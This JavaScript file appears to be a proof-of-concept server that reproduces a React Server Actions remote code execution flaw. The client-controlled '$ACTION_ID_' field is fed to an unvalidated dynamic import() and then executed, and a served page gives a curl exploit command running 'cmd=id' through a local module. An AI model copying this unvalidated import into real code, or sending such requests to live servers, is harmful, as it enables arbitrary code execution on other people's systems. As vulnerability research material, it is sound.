/**
 * Minimal reproduction of the React Server Actions RCE vulnerability.
 * 
 * This server demonstrates the vulnerable code path in decodeAction()
 * where an attacker-controlled $ACTION_ID_ field name leads to arbitrary
 * module import and execution.
 * 
 * The vulnerability is in packages/react-server/src/ReactFlightActionServer.js
 */

import http from 'node:http';
import { fileURLToPath } from 'node:url';
import { dirname, resolve } from 'node:path';

const __filename = fileURLToPath(import.meta.url);
const __dirname = dirname(__filename);

/**
 * Simulates the vulnerable resolveServerReference from:
 * packages/react-server-dom-webpack/src/client/ReactFlightClientConfigBundlerNode.js
 * 
 * Note: ServerManifest is void and never used - no validation!
 */
function resolveServerReference(bundlerConfig, id) {
    const idx = id.lastIndexOf('#');
    const specifier = id.slice(0, idx);
    const name = id.slice(idx + 1);
    // No validation of specifier against any manifest!
    return { specifier, name };
}

const asyncModuleCache = new Map();

/**
 * Simulates the vulnerable preloadModule from:
 * packages/react-server-dom-webpack/src/client/ReactFlightClientConfigBundlerNode.js
 */
async function preloadModule(metadata) {
    const existingPromise = asyncModuleCache.get(metadata.specifier);
    if (existingPromise) {
        return existingPromise;
    }
    
    console.log(`[VULN] Dynamically importing: ${metadata.specifier}`);
    
    // VULNERABILITY: Attacker controls metadata.specifier
    const modulePromise = import(metadata.specifier);
    asyncModuleCache.set(metadata.specifier, modulePromise);
    return modulePromise;
}

/**
 * Simulates requireModule
 */
function requireModule(metadata) {
    const promise = asyncModuleCache.get(metadata.specifier);
    if (!promise) {
        throw new Error('Module not preloaded');
    }
    return promise.then(moduleExports => {
        if (metadata.name === '*') {
            return moduleExports;
        }
        if (metadata.name === '') {
            return moduleExports.default;
        }
        return moduleExports[metadata.name];
    });
}

/**
 * Simulates loadServerReference from:
 * packages/react-server/src/ReactFlightActionServer.js
 */
async function loadServerReference(bundlerConfig, id, bound) {
    const serverReference = resolveServerReference(bundlerConfig, id);
    await preloadModule(serverReference);
    return requireModule(serverReference);
}

/**
 * Simulates the vulnerable decodeAction from:
 * packages/react-server/src/ReactFlightActionServer.js
 * 
 * This is where the vulnerability exists - the $ACTION_ID_ field name
 * is attacker-controlled and bypasses any manifest validation.
 */
async function decodeAction(body, serverManifest) {
    const formData = new FormData();
    let action = null;

    // Iterate through FormData entries
    for (const [key, value] of body.entries()) {
        if (!key.startsWith('$ACTION_')) {
            formData.append(key, value);
            continue;
        }
        
        // VULNERABILITY: $ACTION_ID_ path has no manifest validation!
        if (key.startsWith('$ACTION_ID_')) {
            const id = key.slice(11);  // Everything after '$ACTION_ID_'
            console.log(`[VULN] Received action ID from client: ${id}`);
            action = loadServerReference(serverManifest, id, null);
            continue;
        }
    }

    if (action === null) {
        return null;
    }
    
    // The action is invoked with the remaining FormData bound to first argument
    const fn = await action;
    return fn.bind(null, formData);
}

/**
 * Parse multipart form data (simplified)
 */
async function parseMultipart(req) {
    return new Promise((resolve, reject) => {
        let body = '';
        req.on('data', chunk => body += chunk);
        req.on('end', () => {
            const formData = new FormData();
            const boundary = req.headers['content-type'].split('boundary=')[1];
            const parts = body.split(`--${boundary}`);
            
            for (const part of parts) {
                if (part.includes('Content-Disposition')) {
                    const nameMatch = part.match(/name="([^"]+)"/);
                    if (nameMatch) {
                        const name = nameMatch[1];
                        const valueStart = part.indexOf('\r\n\r\n') + 4;
                        const valueEnd = part.lastIndexOf('\r\n');
                        const value = part.slice(valueStart, valueEnd);
                        formData.append(name, value);
                    }
                }
            }
            resolve(formData);
        });
        req.on('error', reject);
    });
}

const server = http.createServer(async (req, res) => {
    console.log(`\n${req.method} ${req.url}`);
    
    if (req.method === 'POST') {
        try {
            const formData = await parseMultipart(req);
            
            console.log('[INFO] Received FormData fields:');
            for (const [key, value] of formData.entries()) {
                console.log(`  ${key} = ${value}`);
            }
            
            // Simulate the vulnerable decodeAction call
            // serverManifest is void/unused in Node.js bundler config!
            const action = await decodeAction(formData, undefined);
            
            if (action) {
                console.log('[VULN] Invoking action...');
                const result = await action();
                console.log('[VULN] Action result:', result);
                
                res.writeHead(200, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ success: true, result }));
            } else {
                res.writeHead(400, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ error: 'No action found' }));
            }
        } catch (error) {
            console.error('[ERROR]', error);
            res.writeHead(500, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ error: error.message }));
        }
    } else {
        res.writeHead(200, { 'Content-Type': 'text/html' });
        res.end(`
<!DOCTYPE html>
<html>
<head><title>React Server Actions RCE PoC</title></head>
<body>
    <h1>React Server Actions RCE Vulnerability</h1>
    <p>This server demonstrates CVE-XXXX-XXXX in React Server Actions.</p>
    <p>The vulnerability allows arbitrary module import and execution via the
    <code>$ACTION_ID_</code> form field name.</p>
    <h2>Test Form (Safe)</h2>
    <form method="POST">
        <input type="hidden" name="test" value="hello">
        <button type="submit">Submit (no action)</button>
    </form>
    <h2>Exploit Instructions</h2>
    <pre>curl -X POST http://localhost:3000/ \\
  -F '$ACTION_ID_${resolve(__dirname, 'dangerous-module.mjs')}#exec=' \\
  -F 'cmd=id'</pre>
</body>
</html>
        `);
    }
});

const PORT = process.env.PORT || 3333;
server.listen(PORT, () => {
    console.log(`[*] Vulnerable server listening on http://localhost:${PORT}`);
    console.log(`[*] Dangerous module path: ${resolve(__dirname, 'dangerous-module.mjs')}`);
    console.log('\n[*] To exploit, run: ./exploit.sh');
});
